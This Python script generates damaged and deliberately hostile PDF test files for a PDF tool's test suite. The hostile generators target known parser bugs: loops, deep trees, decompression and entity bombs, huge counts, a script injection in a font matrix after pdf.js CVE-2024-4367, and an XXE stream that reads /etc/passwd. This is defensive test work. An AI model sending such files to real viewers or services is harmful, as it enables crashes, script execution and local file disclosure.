"""Makes the damaged and hostile files of this folder. Everything is made from Excise's own sample files or written here.

    python3 make.py damage      # new lines for damaged.tsv, always the same ones
    python3 make.py hostile     # the files in hostile/
    python3 make.py write DIR   # every damaged file, written out, to look at or to give to another tool
"""
import os, random, re, sys, zlib

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SEEDS = os.path.join(os.path.dirname(HERE), 'file-types', 'files', 'pdf')


# ---------------------------------------------------------------- damage

def apply(data, edits):
    """The same few edits as DamagedFile.Apply in Excise.Cli.Tests."""
    for edit in edits.split():
        what, _, rest = edit.partition(':')
        a = rest.split(',') if rest else []
        n = int(a[0]) if a else 0
        if what == 'keep': data = data[:n]
        elif what == 'drop': data = data[n:]
        elif what == 'delete': data = data[:n] + data[n + int(a[1]):]
        elif what == 'insert': data = data[:n] + bytes.fromhex(a[1]) + data[n:]
        elif what == 'set': data = data[:n] + bytes.fromhex(a[1]) + data[n + len(a[1]) // 2:]
        elif what == 'zero': data = data[:n] + bytes(len(data[n:n + int(a[1])])) + data[n + int(a[1]):]
        elif what == 'repeat': data = data[:n + int(a[1])] + data[n:]
        elif what == 'lf-to-crlf': data = data.replace(b'\r\n', b'\n').replace(b'\n', b'\r\n')
        elif what == 'crlf-to-lf': data = data.replace(b'\r\n', b'\n')
        elif what == 'seven-bits': data = bytes(b & 127 for b in data)
        else: raise ValueError(edit)
    return data


def damage(r, data, kind):
    n = len(data)
    at = lambda: r.randrange(20, n - 20)
    hexes = lambda k: bytes(r.randrange(256) for _ in range(k)).hex()
    if kind == 'cut-off': return f'keep:{r.randrange(n // 2, n - 10)}'
    if kind == 'start-lost': return f'drop:{r.randrange(9, n // 4)}'
    if kind == 'sector-lost':
        s = r.randrange(1, n // 512); return f'delete:{s * 512},512'
    if kind == 'sector-zeroed':
        s = r.randrange(0, n // 512); return f'zero:{s * 512},512'
    if kind == 'sector-twice':
        s = r.randrange(1, n // 512); return f'repeat:{s * 512},512'
    if kind == 'sector-of-another-file':
        s = r.randrange(1, n // 512); return f'set:{s * 512},{hexes(512)}'
    if kind == 'end-zeroed': return f'zero:{r.randrange(n // 2, n - 10)},{n}'
    if kind == 'mail-text-before': return 'insert:0,' + b'Content-Type: application/pdf\r\nContent-Transfer-Encoding: binary\r\n\r\n'.hex()
    if kind == 'web-page-after': return f'insert:{n},' + (b'\r\n<html><body>Error 500 while the file was sent</body></html>\r\n' * 40).hex()
    if kind == 'copied-as-text': return 'lf-to-crlf'
    if kind == 'copied-from-windows-as-text': return 'crlf-to-lf'
    if kind == 'seven-bits': return 'seven-bits'
    if kind == 'few-bytes': return ' '.join(f'set:{at()},{hexes(1)}' for _ in range(4))
    if kind == 'many-bytes': return ' '.join(f'set:{at()},{hexes(1)}' for _ in range(24))
    if kind == 'syntax-lost':
        marks = [m for m in re.finditer(rb'endobj|endstream|obj|>>|<<|\[|\]|/Type|/Kids|/Pages|/Root|/Font|/Length|/Filter| R\b', data)]
        picked = sorted(r.sample(marks, 3), key=lambda m: -m.start())
        return ' '.join(f'delete:{m.start()},{len(m[0])}' for m in picked)
    if kind == 'digits-changed':
        digits = [m.start() for m in re.finditer(rb'(?<=[ \n\r])\d(?=\d* (\d+ )?(R|obj|n)|\s*(/|>>|endobj))', data)]
        return ' '.join(f'set:{i},{(48 + r.randrange(10)):02x}' for i in r.sample(digits, min(5, len(digits))))
    raise ValueError(kind)


KINDS = ['cut-off', 'start-lost', 'sector-lost', 'sector-zeroed', 'sector-twice', 'sector-of-another-file', 'end-zeroed',
         'mail-text-before', 'web-page-after', 'copied-as-text', 'copied-from-windows-as-text', 'seven-bits', 'few-bytes',
         'many-bytes', 'syntax-lost', 'digits-changed']
ONCE = {'mail-text-before', 'web-page-after', 'copied-as-text', 'copied-from-windows-as-text', 'seven-bits'}
SEED_FILES = ['cairo', 'chromium-tagged', 'ghostscript-1.3', 'ghostscript-1.7', 'libreoffice-pdfa', 'linearized', 'mupdf',
              'object-streams-2.0', 'restricted-aes-256', 'bytes-before-header']


def damaged():
    r = random.Random('Excise damaged files 1')
    for kind in KINDS:
        for seed in SEED_FILES:
            data = open(os.path.join(SEEDS, seed + '.pdf'), 'rb').read()
            for number in range(1 if kind in ONCE else 3):
                yield f'{kind}-{seed}' + (f'-{number + 1}' if kind not in ONCE else ''), seed + '.pdf', damage(r, data, kind)


# ---------------------------------------------------------------- hostile

TEXT = 'Ordinary page text'
FONT = '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>'


def stream(data, extra=''):
    data = data if isinstance(data, bytes) else data.encode('latin1')
    return b'<< ' + extra.encode() + b' /Length %d >>\nstream\n' % len(data) + data + b'\nendstream'


def packed(data, extra='', times=1):
    data = data if isinstance(data, bytes) else data.encode('latin1')
    for _ in range(times): data = zlib.compress(data, 9)
    return stream(data, '/Filter [' + ' /FlateDecode' * times + ' ] ' + extra)


def pdf(objects, trailer='', root=1):
    """objects: number -> body. Writes a table that is right."""
    out = bytearray(b'%PDF-1.7\n%\xe2\xe3\xcf\xd3\n')
    where = {}
    for number in sorted(objects):
        body = objects[number]
        where[number] = len(out)
        out += b'%d 0 obj\n' % number + (body if isinstance(body, bytes) else body.encode('latin1')) + b'\nendobj\n'
    size = max(objects) + 1
    start = len(out)
    out += b'xref\n0 %d\n0000000000 65535 f \n' % size
    for number in range(1, size):
        out += b'%010d 00000 n \n' % where[number] if number in where else b'0000000000 00000 f \n'
    out += b'trailer\n<< /Size %d /Root %d 0 R %s >>\nstartxref\n%d\n%%%%EOF\n' % (size, root, trailer.encode(), start)
    return bytes(out)


def page(content='', resources='', page_extra='', catalog='', more=None, text_after=True, font=FONT):
    """One ordinary page (objects 1 to 5) with something added. More objects count from 10."""
    show = f'BT /F1 18 Tf 72 700 Td ({TEXT}) Tj ET\n'
    body = content if isinstance(content, bytes) else content.encode('latin1')
    body = body + b'\n' + show.encode() if text_after else show.encode() + body
    objects = {1: f'<< /Type /Catalog /Pages 2 0 R {catalog} >>', 2: '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
               3: f'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R '
                  f'/Resources << /Font << /F1 5 0 R {"" if "/Font+" not in resources else resources.split("/Font+")[1]} >> {resources.split("/Font+")[0]} >> {page_extra} >>',
               4: stream(body), 5: font}
    objects.update(more or {})
    return objects


def loops_and_trees():
    yield 'two-parents-share-kids', 'qpdf 11.10', pdf({1: '<< /Type /Catalog /Pages 2 0 R >>', 2: '<< /Type /Pages /Kids 9 0 R /Count 1 >>',
        9: '[3 0 R 2 0 R]', **{k: v for k, v in page().items() if k > 2}})
    levels = {10 + i: f'<< /Kids [{11 + i} 0 R {11 + i} 0 R] /Limits [(a) (z)] >>' for i in range(40)}
    levels[50] = '<< /Names [(a) [3 0 R /Fit]] /Limits [(a) (z)] >>'
    yield 'name-tree-multiplies', 'qpdf 12.4 (nodes with several parents)', pdf(page(catalog='/Names << /Dests 10 0 R >>', more=levels))
    labels = {10 + i: f'<< /Kids [{11 + i} 0 R {11 + i} 0 R] /Limits [0 9] >>' for i in range(40)}
    labels[50] = '<< /Nums [0 << /S /D >>] /Limits [0 9] >>'
    yield 'page-label-tree-multiplies', 'qpdf 12.4 (nodes with several parents)', pdf(page(catalog='/PageLabels 10 0 R', more=labels))
    tree = {10 + i: f'<< /Type /Pages /Parent {9 + i if i else 2} 0 R /Count 1 /Kids [{11 + i} 0 R {11 + i} 0 R] >>' for i in range(40)}
    objects = page(more=tree); objects[2] = '<< /Type /Pages /Kids [10 0 R] /Count 1 >>'; objects[50] = '<< /Type /Pages /Parent 49 0 R /Count 1 /Kids [3 0 R] >>'
    yield 'page-tree-multiplies', 'qpdf 11.10 (shared /Kids)', pdf(objects)
    outline = {10: '<< /Type /Outlines /First 11 0 R /Last 11 0 R /Count 1 >>', 11: '<< /Title (One) /Parent 10 0 R /First 12 0 R /Last 12 0 R /Next 12 0 R >>',
               12: '<< /Title (Two) /Parent 11 0 R /First 11 0 R /Next 11 0 R /Prev 12 0 R >>'}
    yield 'bookmarks-hold-each-other', 'MuPDF CVE-2025-46206, qpdf, pypdf', pdf(page(catalog='/Outlines 10 0 R', more=outline))
    deep = {10 + i: f'<< /Title (Level) /Parent {9 + i} 0 R /First {11 + i} 0 R /Last {11 + i} 0 R /Count 1 >>' for i in range(20000)}
    deep[10] = '<< /Type /Outlines /First 11 0 R /Last 11 0 R /Count 1 >>'; deep[20010] = '<< /Title (Last) /Parent 20009 0 R >>'
    yield 'bookmarks-20000-deep', 'MuPDF CVE-2025-46206 (stack)', pdf(page(catalog='/Outlines 10 0 R', more=deep))
    yield 'widget-is-its-own-parent', 'MuPDF bug 5101', pdf(page(page_extra='/Annots [10 0 R]', catalog='/AcroForm << /Fields [10 0 R] >>',
        more={10: '<< /Type /Annot /Subtype /Widget /T (a) /Rect [72 600 200 620] /Parent 11 0 R /P 3 0 R >>', 11: '<< /T (b) /Parent 10 0 R /Kids [10 0 R] >>'}))
    fields = {10 + i: f'<< /T (n) /Parent {9 + i} 0 R /Kids [{11 + i} 0 R] >>' for i in range(20000)}
    fields[10] = '<< /T (n) /FT /Tx /Kids [11 0 R] >>'
    fields[20010] = '<< /Type /Annot /Subtype /Widget /Rect [72 600 200 620] /Parent 20009 0 R /V (x) >>'
    yield 'form-field-20000-deep', 'qpdf 12.4 (field depth), pypdf 2026', pdf(page(page_extra='/Annots [20010 0 R]', catalog='/AcroForm << /Fields [10 0 R] >>', more=fields))
    tags = {10: '<< /Type /StructTreeRoot /K 11 0 R /ParentTree << /Nums [0 [11 0 R]] >> >>', 11: '<< /S /P /P 10 0 R /Pg 3 0 R /K [12 0 R 0] >>', 12: '<< /S /P /P 11 0 R /K 11 0 R >>'}
    yield 'tags-hold-each-other', 'Poppler, pdf.js (structure tree loops)', pdf(page(catalog='/MarkInfo << /Marked true >> /StructTreeRoot 10 0 R', page_extra='/StructParents 0', more=tags))
    count = 60000
    tags = {10: '<< /Type /StructTreeRoot /K 11 0 R /ParentTree << /Nums [0 12 0 R] >> >>', 11: '<< /S /P /P 10 0 R /Pg 3 0 R /K [' + ' '.join(map(str, range(count))) + '] >>',
            12: '[' + '11 0 R ' * count + ']'}
    yield 'page-of-60000-tags', 'MuPDF 1.27 (quadratic marked content)', pdf(page(''.join(f'/P <</MCID {i}>> BDC EMC\n' for i in range(count)),
        catalog='/MarkInfo << /Marked true >> /StructTreeRoot 10 0 R', page_extra='/StructParents 0', more=tags))
    threads = {10: '[11 0 R]', 11: '<< /Type /Thread /F 12 0 R >>', 12: '<< /Type /Bead /T 11 0 R /N 12 0 R /V 12 0 R /P 3 0 R /R [0 0 9 9] >>'}
    yield 'article-bead-follows-itself', 'pypdf 2026 (article threads)', pdf(page(catalog='/Threads 10 0 R', page_extra='/B [12 0 R]', more=threads))


def tables():
    good = pdf(page())
    yield 'start-pointer-is-a-word', 'pypdf 2026 (startxref)', re.sub(rb'startxref\n\d+', b'startxref\nnowhere', good)
    yield 'start-pointer-of-40-digits', 'pypdf 2026 (startxref)', re.sub(rb'startxref\n\d+', b'startxref\n' + b'9' * 40, good)
    yield 'no-root-and-a-size-of-2-billion', 'pypdf CVE (missing /Root with a large /Size)', re.sub(rb'/Size \d+ /Root 1 0 R', b'/Size 2147483647', good)
    yield 'table-ends-early', 'pypdf 2026 (end of file in the table)', good[:good.index(b'xref\n0') + 30]
    yield 'table-claims-2-billion-entries', 'PDF.js, pypdf', re.sub(rb'xref\n0 \d+', b'xref\n0 2147483647', good)
    yield 'only-a-header', 'qpdf 12.4', b'%PDF-1.7\n'
    yield 'object-at-another-objects-place', 'qpdf 12.4', good.replace(b'%010d 00000 n' % good.index(b'4 0 obj'), b'%010d 00000 n' % good.index(b'5 0 obj'))

    def by_stream(widths, rows, index=None, objects=None, extra=''):
        out = bytearray(b'%PDF-1.7\n'); where = {}
        for number, body in sorted((objects or page()).items()):
            where[number] = len(out)
            out += b'%d 0 obj\n' % number + (body if isinstance(body, bytes) else body.encode('latin1')) + b'\nendobj\n'
        start = len(out)
        data = rows(where, start)
        out += b'99 0 obj\n' + stream(data, f'/Type /XRef /W {widths} /Size 100 {index or ""} /Root 1 0 R {extra}') + b'\nendobj\nstartxref\n%d\n%%%%EOF\n' % start
        return bytes(out)
    row = lambda t, a, b: bytes([t]) + a.to_bytes(4, 'big') + bytes([b])
    rows = lambda where, start: b''.join(row(1, where[i], 0) if i in where else row(1, start, 0) if i == 99 else row(0, 0, 0) for i in range(100))
    yield 'table-columns-of-no-width', 'pypdf 2026 (zero-width /W)', by_stream('[0 0 0]', lambda w, s: b'', '/Index [0 2147483647]')
    yield 'table-columns-of-2-billion', 'qpdf, PDFium', by_stream('[1 2147483647 2147483647]', rows)
    yield 'object-stream-inside-itself', 'qpdf 11.10', by_stream('[1 4 1]', lambda w, s: b''.join(
        row(2, 20, 0) if i in (20, 21) else row(1, w[i], 0) if i in w else row(1, s, 0) if i == 99 else row(0, 0, 0) for i in range(100)),
        objects=page(catalog='/Lang 21 0 R', more={20: stream('20 0 21 3 << >> (en)', '/Type /ObjStm /N 2 /First 10')}))
    yield 'predictor-row-of-2-billion', 'qpdf 12.4, pypdf 2026 (predictor)', by_stream('[1 4 1]', rows, extra='').replace(b'/Type /XRef', b'/Type /XRef /DecodeParms << /Predictor 12 /Columns 2147483647 /Colors 32 /BitsPerComponent 16 >>')
    body = good[good.index(b'\n1 0 obj'):]
    linear = b'%PDF-1.7\n9 0 obj\n<< /Linearized 1 /L 2147483647 /H [ 9 2147483647 ] /O 3 /E 9 /N 2147483647 /T 9 >>\nendobj' + body
    yield 'fast-web-view-counts-of-2-billion', 'qpdf 12.4 (hint tables)', linear


def filters():
    text = f'BT /F1 18 Tf 72 700 Td ({TEXT}) Tj ET\n'.encode()
    bomb = b'q Q ' * 30_000_000
    objects = page(); objects[3] = objects[3].replace('/Contents 4 0 R', '/Contents [4 0 R 10 0 R]')
    objects[10] = packed(bomb, times=2)
    yield 'second-part-unpacks-to-120-MB', 'pypdf, MuPDF, pdf.js (unpacking)', pdf(objects)
    run = b'\x81 ' * 60000 + b'\x80'
    for _ in range(2): run = b''.join(bytes([len(run[i:i + 128]) - 1]) + run[i:i + 128] for i in range(0, len(run), 128)) + b'\x80'
    objects = page(); objects[3] = objects[3].replace('/Contents 4 0 R', '/Contents [4 0 R 10 0 R]')
    objects[10] = stream(run, '/Filter [' + '/RunLengthDecode ' * 3 + ']')
    yield 'run-lengths-in-run-lengths', 'pypdf 2026 (RunLength)', pdf(objects)
    data = text
    for _ in range(60): data = zlib.compress(data)
    objects = page(); objects[4] = stream(data, '/Filter [' + '/FlateDecode ' * 60 + ']')
    yield '60-filters', 'qpdf 12.4 (more than 25 filters)', pdf(objects)
    objects = page(); objects[4] = stream(text, '/Filter [' + '/FlateDecode ' * 100000 + ']')
    yield '100000-filters', 'qpdf 12.4 (more than 25 filters)', pdf(objects)
    objects = page(); objects[3] = objects[3].replace('/Contents 4 0 R', '/Contents [' + '4 0 R ' * 50000 + ']')
    yield 'page-of-50000-parts', 'pypdf 2026 (array-based streams)', pdf(objects)
    objects = page(); objects[3] = objects[3].replace('/Contents 4 0 R', '/Contents [' + '77 0 R ' * 100000 + '4 0 R]')
    yield '100000-missing-parts', 'pypdf 2026 (repeated missing references)', pdf(objects)
    for name, filter_name in (('85', 'A85'), ('hex', 'AHx')):
        yield f'inline-image-{name}-never-ends', 'pypdf CVE-2025-55197 and 2026', pdf(page('q BI /W 9 /H 9 /BPC 8 /CS /G /F /' + filter_name + ' ID ' + '4142' * 50000, text_after=False))
    yield 'inline-image-starts-100000-times', 'pypdf 2026', pdf(page('BI /W 1 /H 1 ID \n' * 100000, text_after=False))
    lzw = bytes([0x80, 0x0b, 0x60, 0x50]) * 1000
    objects = page(resources='/XObject << /X 10 0 R >>', content='q 9 0 0 9 9 9 cm /X Do Q',
                   more={10: stream(lzw, '/Type /XObject /Subtype /Image /Width 60000 /Height 60000 /BitsPerComponent 8 /ColorSpace /DeviceRGB /Filter /LZWDecode /DecodeParms << /Predictor 15 /Colors 1000000 /Columns 60000 >>')})
    yield 'image-row-overflows', 'pypdf 2026, Foxit, PDFium (predictor)', pdf(objects)


def fonts():
    def with_map(cmap):
        font = '<< /Type /Font /Subtype /Type0 /BaseFont /Helvetica /Encoding /Identity-H /DescendantFonts [11 0 R] /ToUnicode 12 0 R >>'
        return pdf(page('BT /F2 9 Tf 72 500 Td <00010002> Tj ET', '/Font+/F2 10 0 R', more={
            10: font, 11: '<< /Type /Font /Subtype /CIDFontType2 /BaseFont /Helvetica /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> >>',
            12: packed('/CIDInit /ProcSet findresource begin begincmap 1 begincodespacerange <0000> <FFFF> endcodespacerange\n' + cmap + '\nendcmap')}))
    yield 'letter-table-of-4-billion', 'pypdf 2026 (large /ToUnicode)', with_map('1 beginbfrange <00000000> <FFFFFFFF> <0000> endbfrange')
    yield 'letter-table-of-20000-full-ranges', 'pypdf 2026 (large /ToUnicode)', with_map('20000 beginbfrange\n' + '<0000> <FFFF> <0000>\n' * 20000 + 'endbfrange')
    yield 'letter-stands-for-a-million', 'pypdf 2026 (large /ToUnicode)', with_map('1 beginbfchar <0001> <' + '0041' * 1000000 + '> endbfchar')
    yield 'width-range-of-2-billion', 'pypdf 2026 (/W ranges)', pdf(page('BT /F2 9 Tf 72 500 Td <00010002> Tj ET', '/Font+/F2 10 0 R', more={
        10: '<< /Type /Font /Subtype /Type0 /BaseFont /Helvetica /Encoding /Identity-H /DescendantFonts [11 0 R] >>',
        11: '<< /Type /Font /Subtype /CIDFontType2 /BaseFont /Helvetica /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> /W [0 2147483647 500] >>'}))
    yield 'letter-codes-of-2-billion', 'PDFium, Poppler (/FirstChar)', pdf(page('BT /F2 9 Tf 72 500 Td (AB) Tj ET', '/Font+/F2 10 0 R', more={
        10: '<< /Type /Font /Subtype /TrueType /BaseFont /Arial /FirstChar -2147483648 /LastChar 2147483647 /Widths [500 500] /Encoding << /Differences [2147483647 /A /B] >> >>'}))
    yield 'font-matrix-holds-a-script', 'pdf.js CVE-2024-4367', pdf(page('BT /F2 9 Tf 72 500 Td (AB) Tj ET', '/Font+/F2 10 0 R', more={
        10: "<< /Type /Font /Subtype /Type1 /BaseFont /Script /FirstChar 65 /LastChar 66 /Widths [500 500] /FontMatrix [1 2 3 4 5 (0\\); alert\\('no'\\)//)] /FontDescriptor 11 0 R >>",
        11: '<< /Type /FontDescriptor /FontName /Script /Flags 4 /FontBBox [0 0 9 9] /ItalicAngle 0 /Ascent 9 /Descent 0 /CapHeight 9 /StemV 9 >>'}))
    glyphs = {20 + i: stream('1000 0 d0 BT /T 1 Tf ' + ('(' + chr(66 + i) * 10 + ') Tj') + ' ET' if i < 11 else '1000 0 d0 0 0 500 500 re f') for i in range(12)}
    names = ' '.join(f'/g{i} {20 + i} 0 R' for i in range(12))
    letters = {10: f'<< /Type /Font /Subtype /Type3 /FontBBox [0 0 1000 1000] /FontMatrix [0.001 0 0 0.001 0 0] /CharProcs << {names} >> /Encoding << /Differences [65 '
                   + ' '.join(f'/g{i}' for i in range(12)) + '] >> /FirstChar 65 /LastChar 76 /Widths [' + '1000 ' * 12 + '] /Resources << /Font << /T 10 0 R >> >> >>', **glyphs}
    yield 'drawn-letters-multiply', 'pdf.js, Poppler (nested Type 3)', pdf(page('BT /T 9 Tf 72 500 Td (A) Tj ET', '/Font+/T 10 0 R', more=letters, text_after=False))
    head = lambda n: b'\0\1\0\0' + n.to_bytes(2, 'big') + b'\xff' * 6
    broken = head(3) + b''.join(t + b'\0\0\0\0' + o.to_bytes(4, 'big') + l.to_bytes(4, 'big') for t, o, l in
                                ((b'glyf', 60, 0xFFFFFFF0), (b'loca', 0xFFFFFFF0, 64), (b'maxp', 60, 6))) + b'\0\1\0\0\xff\xff' + b'\xff' * 200
    yield 'font-tables-outside-the-font', 'Poppler, FreeType, MuPDF (TrueType tables)', pdf(page('BT /F2 9 Tf 72 500 Td (AB) Tj ET', '/Font+/F2 10 0 R', more={
        10: '<< /Type /Font /Subtype /TrueType /BaseFont /Broken /FirstChar 65 /LastChar 66 /Widths [500 500] /FontDescriptor 11 0 R >>',
        11: '<< /Type /FontDescriptor /FontName /Broken /Flags 32 /FontBBox [0 0 9 9] /ItalicAngle 0 /Ascent 9 /Descent 0 /CapHeight 9 /StemV 9 /FontFile2 12 0 R >>',
        12: stream(broken, f'/Length1 {len(broken)}')}))


def drawing():
    def chain(kind, entry, inner):
        return {20 + i: (kind(i, inner(i) if i < 11 else '0 0 5 5 re f', f'/Resources << {entry(21 + i)} >>' if i < 11 else '')) for i in range(12)}
    form = lambda i, content, res: stream(content, f'/Type /XObject /Subtype /Form /BBox [0 0 99 99] {res}')
    tile = lambda i, content, res: stream(content, f'/Type /Pattern /PatternType 1 /PaintType 1 /TilingType 1 /BBox [0 0 99 99] /XStep 99 /YStep 99 {res}')
    yield 'patterns-multiply', 'Poppler, pdf.js (nested patterns)', pdf(page('/Pattern cs /P scn 72 72 99 99 re f', '/Pattern << /P 20 0 R >>',
        more=chain(tile, lambda n: f'/Pattern << /P {n} 0 R >>', lambda i: '/Pattern cs /P scn ' + '0 0 9 9 re f ' * 10), text_after=False))
    masks = {}
    for i in range(12):
        gs = f'/ExtGState << /G << /SMask << /S /Luminosity /G {21 + i} 0 R >> >> >>' if i < 11 else ''
        masks[20 + i] = stream(('q /G gs 0 0 9 9 re f Q ' * 10) if i < 11 else '0 0 9 9 re f', f'/Type /XObject /Subtype /Form /BBox [0 0 99 99] /Group << /S /Transparency /CS /DeviceGray >> /Resources << {gs} >>')
    yield 'soft-masks-multiply', 'pdf.js, MuPDF (nested masks)', pdf(page('q /G gs 72 72 99 99 re f Q', '/ExtGState << /G << /SMask << /S /Luminosity /G 20 0 R >> >> >>', more=masks, text_after=False))
    looks = {10: '<< /Type /Annot /Subtype /Stamp /Rect [72 72 172 172] /AP << /N 20 0 R >> >>', **chain(form, lambda n: f'/XObject << /X {n} 0 R >>', lambda i: '/X Do ' * 10)}
    yield 'stamp-multiplies', 'MuPDF, pdf.js (nested forms)', pdf(page(page_extra='/Annots [10 0 R]', more=looks))
    yield 'dashes-of-a-millionth', 'MuPDF, Cairo, pdf.js (dashes)', pdf(page('[0.000001] 0 d 1 w 0 100 m 600 100 l S 0 0 600 700 re S'))
    yield 'numbers-past-every-limit', 'PDFium, Skia, Cairo', pdf(page('q 1e38 0 0 1e38 1e38 1e38 cm 99999999999999999999999999999999999999999999 0 m 1 1 l 1e38 w S Q q ' + '9' * 400 + ' 0 0 1 0 0 cm 0 0 1 1 re f Q'))
    yield 'letters-of-a-billion-points', 'PDFium, Poppler', pdf(page('BT /F1 1000000000 Tf 100000 Tz 9e30 TL 0 0 Td (Big) Tj T* (Big) Tj ET'))
    yield 'clips-50000-deep', 'Skia, Cairo', pdf(page('q 0 0 600 700 re W n ' * 50000, text_after=False))
    yield 'sampled-function-of-2-to-the-128', 'Poppler (SampledFunction overflow)', pdf(page('/S sh', '/Shading << /S << /ShadingType 1 /ColorSpace /DeviceRGB /Function 10 0 R >> >>', more={
        10: stream(b'\0' * 64, '/FunctionType 0 /Domain [0 1 0 1 0 1 0 1] /Range [0 1 0 1 0 1] /Size [2147483647 2147483647 2147483647 2147483647] /BitsPerSample 32')}, text_after=False))
    yield 'shading-of-a-million-patches', 'PDFium, Poppler (meshes)', pdf(page('/S sh', '/Shading << /S 10 0 R >>', more={
        10: packed(bytes(i * 37 % 251 for i in range(3_000_000)), '/ShadingType 7 /ColorSpace /DeviceRGB /BitsPerCoordinate 8 /BitsPerComponent 8 /BitsPerFlag 8 /Decode [0 600 0 700 0 1 0 1 0 1]')}, text_after=False))
    yield 'image-size-overflows', 'MuPDF CVE-2026-3308', pdf(page('q 99 0 0 99 72 72 cm /X Do Q', '/XObject << /X 10 0 R >>', more={
        10: stream(b'\0' * 64, '/Type /XObject /Subtype /Image /Width 65537 /Height 65537 /BitsPerComponent 16 /ColorSpace [/DeviceN [' + ' '.join(f'/C{i}' for i in range(32)) + '] /DeviceRGB << /FunctionType 4 /Domain [' + '0 1 ' * 32 + '] /Range [0 1 0 1 0 1] /Length 0 >>]')}))
    yield 'page-of-20000-notes', 'Poppler (too many annotations)', pdf(page(page_extra='/Annots [' + ' '.join(f'{10 + i} 0 R' for i in range(20000)) + ']',
        more={10 + i: '<< /Type /Annot /Subtype /Square /Rect [72 72 90 90] /C [1 0 0] >>' for i in range(20000)}))


def details():
    for name, style in (('roman', 'R'), ('letters', 'A')):
        yield f'page-number-in-{name}-of-2-billion', 'pypdf 2026 (page labels)', pdf(page(catalog=f'/PageLabels << /Nums [0 << /S /{style} /St 2147483647 >>] >>'))
    laughs = '<?xpacket begin="" id="W5M0MpCehiHzreSzNTczkc9d"?><!DOCTYPE x [<!ENTITY a0 "ha">' + ''.join(
        f'<!ENTITY a{i} "{"&a%d;" % (i - 1) * 10}">' for i in range(1, 12)) + ']><x:xmpmeta xmlns:x="adobe:ns:meta/">&a11;</x:xmpmeta><?xpacket end="w"?>'
    yield 'metadata-of-a-billion-laughs', 'pypdf CVE (XMP entity declarations)', pdf(page(catalog='/Metadata 10 0 R', more={10: stream(laughs, '/Type /Metadata /Subtype /XML')}))
    outside = '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY f SYSTEM "file:///etc/passwd"><!ENTITY w SYSTEM "http://127.0.0.1:9/x">]><x:xmpmeta xmlns:x="adobe:ns:meta/">&f;&w;</x:xmpmeta>'
    yield 'metadata-asks-for-a-file', 'Acrobat, iText (XML external entities)', pdf(page(catalog='/Metadata 10 0 R', more={10: stream(outside, '/Type /Metadata /Subtype /XML')}))
    yield 'password-key-of-no-length', 'qpdf 12.4 (empty RC4 key)', pdf(page(), '/ID [<00> <00>] /Encrypt << /Filter /Standard /V 2 /R 3 /Length 0 /P -4 /O <' + '00' * 32 + '> /U <' + '00' * 32 + '> >>')
    yield 'user-unit-of-10-to-the-30', 'PDFium, pdf.js', pdf(page(page_extra='/UserUnit 1' + '0' * 30))
    objects = page(); objects[3] = objects[3].replace('[0 0 612 792]', '[1e30 -1e30 -1e30 1e30]')
    yield 'page-size-past-every-limit', 'PDFium, pdf.js', pdf(objects)
    objects = page(); objects[3] = objects[3].replace('[0 0 612 792]', '[0 0 0 0]')
    yield 'page-of-no-size', 'PDFium, pdf.js', pdf(objects)


def hostile():
    for group in (loops_and_trees, tables, filters, fonts, drawing, details):
        yield from group()


if __name__ == '__main__':
    what = sys.argv[1] if len(sys.argv) > 1 else ''
    if what == 'damage':
        for line in damaged(): print('\t'.join(line))
    elif what == 'hostile':
        for name, source, data in hostile():
            # The larger ones are packed: git and the disk hold them, and nobody opens one by accident.
            import gzip
            with open(os.path.join(HERE, 'hostile', name + '.pdf.gz'), 'wb') as f: f.write(gzip.compress(data, 9, mtime=0))
            print(name, source, len(data), sep='\t')
    elif what == 'write':
        os.makedirs(sys.argv[2], exist_ok=True)
        for line in open(os.path.join(HERE, 'damaged.tsv'), encoding='utf8'):
            if line.startswith('#') or not line.strip(): continue
            name, seed, edits = line.rstrip('\n').split('\t')[:3]
            data = apply(open(os.path.join(SEEDS, seed), 'rb').read(), edits)
            with open(os.path.join(sys.argv[2], name + '.pdf'), 'wb') as f: f.write(data)
        import gzip
        for name in sorted(os.listdir(os.path.join(HERE, 'hostile'))):
            with open(os.path.join(sys.argv[2], name[:-3]), 'wb') as f: f.write(gzip.open(os.path.join(HERE, 'hostile', name)).read())
    else:
        sys.exit(__doc__)
